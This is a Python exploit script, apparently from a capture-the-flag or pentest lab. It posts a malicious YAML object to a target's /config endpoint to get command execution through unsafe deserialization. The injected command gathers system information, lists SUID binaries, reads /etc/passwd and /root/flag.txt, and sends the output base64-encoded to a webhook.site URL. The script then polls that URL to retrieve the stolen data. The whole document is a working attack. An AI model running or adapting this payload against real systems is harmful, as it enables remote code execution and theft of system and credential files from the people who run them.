import json, urllib.request, time, base64, traceback

BASE='https://e144b6e1-6cb8-43e4-a1eb-527ca522abe4.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def http(url, data=None, ctype=None, method=None):
    h={'User-Agent':UA}
    if isinstance(data,str): data=data.encode()
    if ctype: h['Content-Type']=ctype
    r=urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=40) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:1500]
    except Exception as e:
        return -1, 'ERR '+repr(e)
try:
    s,b=http('https://webhook.site/token')
    log('WH_TOKEN_GET', f"{s} {b[:300]!r}")
    if s != 200 or not b.strip().startswith('{'):
        s,b=http('https://webhook.site/token', data='{}', ctype='application/json')
        log('WH_TOKEN_POST', f"{s} {b[:300]!r}")
    uuid=json.loads(b)['uuid']
    log('WH_UUID', uuid)
    recon_cmd = "(id; echo ---; pwd; echo ---; ls -la /app; echo ---; ls -la /app/* 2>/dev/null | head -80; echo ---; find / -perm -4000 -type f 2>/dev/null; echo ---; head -30 /etc/passwd; echo ---; ls -la /root/ 2>&1; echo ---; cat /root/flag.txt 2>&1) > /tmp/recon.txt 2>&1; python3 -c \"import urllib.request,base64; d=open('/tmp/recon.txt','rb').read(); urllib.request.urlopen(urllib.request.Request('https://webhook.site/"+uuid+"', data=base64.b64encode(d), headers={'User-Agent':'x','Content-Type':'text/plain'}), timeout=25)\""
    y = '!!python/object/apply:subprocess.call [["sh","-c",'+json.dumps(recon_cmd)+']]\n'
    s,b=http(BASE+'/config', y, 'application/x-yaml')
    log('CONFIG_POST', f"{s} {b[:400]!r}")
    time.sleep(4)
    s,b=http(f'https://webhook.site/token/{uuid}/requests?sort=newest&per_page=5')
    log('WH_RAW_STATUS', str(s))
    try:
        reqs=json.loads(b)['data']
        if reqs:
            content=reqs[0].get('content','')
            log('EXFIL_B64_LEN', str(len(content)))
            log('EXFIL_DECODED', base64.b64decode(content).decode('utf-8','replace'))
        else:
            log('WH_EMPTY', b[:400])
    except Exception as e:
        log('WH_PARSE_ERR', repr(e)+' '+b[:600])
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('pt-exfil.txt','w').write('\n\n'.join(out))
